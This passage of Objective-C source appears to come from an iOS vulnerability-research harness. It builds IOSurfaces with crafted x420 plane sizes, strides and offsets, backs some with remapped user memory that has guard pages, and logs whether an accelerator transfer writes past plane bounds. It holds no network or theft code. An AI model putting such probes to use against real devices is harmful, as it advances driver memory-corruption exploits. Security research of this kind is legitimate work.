                else if (hfCases[ci].srcKind == 1) curSrc = src1024x16;
                else curSrc = src1024;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", hfCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (hfCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, hfCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, hfCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, hfCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *hfProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(hfCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(hfCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(hfCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(hfCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(hfCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(hfCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(hfCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(hfCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(hfCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(hfCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(hfCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(hfCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    hfProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef hfSurf = IOSurfaceCreate((__bridge CFDictionaryRef)hfProps);
                if (hfSurf) {
                    size_t hfSz = IOSurfaceGetAllocSize(hfSurf);
                    size_t hfPl = IOSurfaceGetPlaneCount(hfSurf);
                    if (!uPtr && IOSurfaceLock(hfSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(hfSurf);
                        if (wb && hfSz > 0) memset(wb, 0x11, hfSz);
                        IOSurfaceUnlock(hfSurf, 0, NULL);
                    }
                    if (hfCases[ci].useAliasProt && uPtr && hfCases[ci].protOff + hfCases[ci].protLen <= hfCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + hfCases[ci].protOff, hfCases[ci].protLen, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t hfKr = (kern_return_t)0xe00002c7;
                    @try {
                        hfKr = fTransfer(accel, curSrc, hfSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; hfKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (hfCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:hfCases[ci].allocSz];
                            for (size_t ti = hfCases[ci].p0Sz; ti < hfCases[ci].p0Sz + 16 && ti < hfCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = hfCases[ci].p1Off + hfCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < hfCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = hfCases[ci].protOff; ti < hfCases[ci].protOff + hfCases[ci].protLen && ti < hfCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(hfSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(hfSurf);
                        if (wb && hfSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:hfSz];
                            for (size_t ti = hfCases[ci].p0Sz; ti < hfCases[ci].p0Sz + 16 && ti < hfSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = hfCases[ci].p1Off + hfCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < hfSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(hfSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *hfLine = hfCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           hfCases[ci].tag, hfSz, hfPl, (unsigned)hfKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           hfCases[ci].tag, hfSz, hfPl, (unsigned)hfKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:hfLine];
                    [report appendFormat:@"%@\n", hfLine];
                    CFRelease(hfSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", hfCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (hfCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + hfCases[ci].protOff, hfCases[ci].protLen, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, hfCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, hfCases[ci].allocSz);
            }
            if (src8192) CFRelease(src8192);
            if (src4096) CFRelease(src4096);
            if (src1024x16) CFRelease(src1024x16);
            if (src1024) CFRelease(src1024);
        } else if (self.mode == KPRebootIsolationModeAutoX420_DestWidthCapAndDARTWindow) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src1024x16 = makeBgraSrc(1024, 16);
            IOSurfaceRef src4096x16 = makeBgraSrc(4096, 16);
            IOSurfaceRef src8192 = makeBgraSrc(8192, 64);
            struct KPWidthCapContigCase {
                const char *tag;
                int srcKind; // 0=1024x16, 1=4096x16, 2=8192x64
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                size_t protOff;
                size_t protLen;
            };
            static const struct KPWidthCapContigCase wcCases[6] = {
                { "s8192_w49152_b49152",   2, 49152, 16, 49152,  786432, 1572864, 393216, 2359296, NO,       0,     0 },
                { "s8192_w65536_b65536",   2, 65536, 16, 65536, 1048576, 2097152, 524288, 3145728, NO,       0,     0 },
                { "s1024_w8192_contig",    0,  8192, 16,  8192,  131072,  131072,  65536,  262144, NO,       0,     0 },
                { "s1024_w8192_b8256",     0,  8192, 16,  8256,  132096,  196608,  66048,  278528, NO,       0,     0 },
                { "u4096_w32768_p0contig", 1, 32768, 16, 32768,  524288,  557056, 262144,  884736, YES,  819200, 32768 },
                { "u4096_w32768_b34816",   1, 32768, 16, 34816,  557056,  622592, 278528,  966656, YES,  901120, 49152 }
            };
            for (size_t ci = 0; ci < sizeof(wcCases) / sizeof(wcCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", wcCases[ci].tag]];
                IOSurfaceRef curSrc = nil;
                if (wcCases[ci].srcKind == 2) curSrc = src8192;
                else if (wcCases[ci].srcKind == 1) curSrc = src4096x16;
                else curSrc = src1024x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", wcCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (wcCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, wcCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, wcCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, wcCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *wcProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(wcCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(wcCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(wcCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wcCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(wcCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wcCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(wcCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wcCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(wcCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wcCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(wcCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(wcCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    wcProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef wcSurf = IOSurfaceCreate((__bridge CFDictionaryRef)wcProps);
                if (wcSurf) {
                    size_t wcSz = IOSurfaceGetAllocSize(wcSurf);
                    size_t wcPl = IOSurfaceGetPlaneCount(wcSurf);
                    if (!uPtr && IOSurfaceLock(wcSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(wcSurf);
                        if (wb && wcSz > 0) memset(wb, 0x11, wcSz);
                        IOSurfaceUnlock(wcSurf, 0, NULL);
                    }
                    if (wcCases[ci].useAliasProt && uPtr && wcCases[ci].protOff + wcCases[ci].protLen <= wcCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + wcCases[ci].protOff, wcCases[ci].protLen, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t wcKr = (kern_return_t)0xe00002c7;
                    @try {
                        wcKr = fTransfer(accel, curSrc, wcSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; wcKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (wcCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:wcCases[ci].allocSz];
                            for (size_t ti = wcCases[ci].p0Sz; ti < wcCases[ci].p0Sz + 16 && ti < wcCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = wcCases[ci].p1Off + wcCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < wcCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = wcCases[ci].protOff; ti < wcCases[ci].protOff + wcCases[ci].protLen && ti < wcCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(wcSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(wcSurf);
                        if (wb && wcSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:wcSz];
                            for (size_t ti = wcCases[ci].p0Sz; ti < wcCases[ci].p0Sz + 16 && ti < wcSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = wcCases[ci].p1Off + wcCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < wcSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(wcSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *wcLine = wcCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           wcCases[ci].tag, wcSz, wcPl, (unsigned)wcKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           wcCases[ci].tag, wcSz, wcPl, (unsigned)wcKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:wcLine];
                    [report appendFormat:@"%@\n", wcLine];
                    CFRelease(wcSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", wcCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (wcCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + wcCases[ci].protOff, wcCases[ci].protLen, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, wcCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, wcCases[ci].allocSz);
            }
            if (src8192) CFRelease(src8192);
            if (src4096x16) CFRelease(src4096x16);
            if (src1024x16) CFRelease(src1024x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_MaxDestAndStrideFormula) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src1024x16 = makeBgraSrc(1024, 16);
            IOSurfaceRef src4096x16 = makeBgraSrc(4096, 16);
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            struct KPMaxDestStrideCase {
                const char *tag;
                int srcKind; // 0=1024x16, 1=4096x16, 2=16384x16
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                size_t protOff;
                size_t protLen;
            };
            static const struct KPMaxDestStrideCase msCases[6] = {
                { "s16384_w65536_h16",       2, 65536, 16, 65536, 1048576, 2097152, 524288, 3145728, NO,       0,     0 },
                { "s16384_w73728_h16",       2, 73728, 16, 73728, 1179648, 2359296, 589824, 3538944, NO,       0,     0 },
                { "s16384_w81920_h16",       2, 81920, 16, 81920, 1310720, 2621440, 655360, 3932160, NO,       0,     0 },
                { "s1024_w4096_b8192",       0,  4096, 16,  8192,  131072,  262144,  65536,  393216, NO,       0,     0 },
                { "s1024_w4096_b12288",      0,  4096, 16, 12288,  196608,  393216,  98304,  589824, NO,       0,     0 },
                { "u4096_w32768_b65536_pg",  1, 32768, 16, 65536, 1048576, 1048576, 524288, 1703936, YES, 1572864, 32768 }
            };
            for (size_t ci = 0; ci < sizeof(msCases) / sizeof(msCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", msCases[ci].tag]];
                IOSurfaceRef curSrc = nil;
                if (msCases[ci].srcKind == 2) curSrc = src16384x16;
                else if (msCases[ci].srcKind == 1) curSrc = src4096x16;
                else curSrc = src1024x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", msCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (msCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, msCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, msCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, msCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *msProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(msCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(msCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(msCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(msCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(msCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(msCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(msCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(msCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(msCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(msCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(msCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(msCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    msProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef msSurf = IOSurfaceCreate((__bridge CFDictionaryRef)msProps);
                if (msSurf) {
                    size_t msSz = IOSurfaceGetAllocSize(msSurf);
                    size_t msPl = IOSurfaceGetPlaneCount(msSurf);
                    if (!uPtr && IOSurfaceLock(msSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(msSurf);
                        if (wb && msSz > 0) memset(wb, 0x11, msSz);
                        IOSurfaceUnlock(msSurf, 0, NULL);
                    }
                    if (msCases[ci].useAliasProt && uPtr && msCases[ci].protOff + msCases[ci].protLen <= msCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + msCases[ci].protOff, msCases[ci].protLen, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t msKr = (kern_return_t)0xe00002c7;
                    @try {
                        msKr = fTransfer(accel, curSrc, msSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; msKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (msCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:msCases[ci].allocSz];
                            for (size_t ti = msCases[ci].p0Sz; ti < msCases[ci].p0Sz + 16 && ti < msCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = msCases[ci].p1Off + msCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < msCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = msCases[ci].protOff; ti < msCases[ci].protOff + msCases[ci].protLen && ti < msCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(msSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(msSurf);
                        if (wb && msSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:msSz];
                            for (size_t ti = msCases[ci].p0Sz; ti < msCases[ci].p0Sz + 16 && ti < msSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = msCases[ci].p1Off + msCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < msSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(msSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *msLine = msCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           msCases[ci].tag, msSz, msPl, (unsigned)msKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           msCases[ci].tag, msSz, msPl, (unsigned)msKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:msLine];
                    [report appendFormat:@"%@\n", msLine];
                    CFRelease(msSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", msCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (msCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + msCases[ci].protOff, msCases[ci].protLen, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, msCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, msCases[ci].allocSz);
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src4096x16) CFRelease(src4096x16);
            if (src1024x16) CFRelease(src1024x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_WidthAbortAndSourceBounds) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src1024x16 = makeBgraSrc(1024, 16);
            IOSurfaceRef src4096x16 = makeBgraSrc(4096, 16);
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            struct KPAbortBoundsCase {
                const char *tag;
                int srcKind; // 0=1024x16, 1=4096x16, 2=16384x16
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                size_t protOff;
                size_t protLen;
            };
            static const struct KPAbortBoundsCase abCases[6] = {
                { "s16384_w65600_h16",    2, 65600, 16,  65600,      0, 1049600, 2162688,  524800, 3145728, NO,      0,     0 },
                { "s16384_w69632_h16",    2, 69632, 16,  69632,      0, 1114112, 2228224,  557056, 3538944, NO,      0,     0 },
                { "s16384_w73728_b2w",    2, 73728, 16, 147456,      0, 2359296, 2359296, 1179648, 3538944, NO,      0,     0 },
                { "s16384_w65536_h4",     2, 65536,  4,  65536,      0,  262144,  524288,  131072,  786432, NO,      0,     0 },
                { "s1024_w8192_revplane", 0,  8192, 16,   8192, 196608,  131072,       0,   65536,  393216, NO,      0,     0 },
                { "u4096_w32768_p0prot",  1, 32768, 16,  32768,      0,  524288,  589824,  262144,  884736, YES, 524288, 32768 }
            };
            for (size_t ci = 0; ci < sizeof(abCases) / sizeof(abCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", abCases[ci].tag]];
                IOSurfaceRef curSrc = nil;
                if (abCases[ci].srcKind == 2) curSrc = src16384x16;
                else if (abCases[ci].srcKind == 1) curSrc = src4096x16;
                else curSrc = src1024x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", abCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (abCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, abCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, abCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, abCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *abProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(abCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(abCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(abCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(abCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(abCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(abCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(abCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(abCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(abCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(abCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(abCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(abCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(abCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
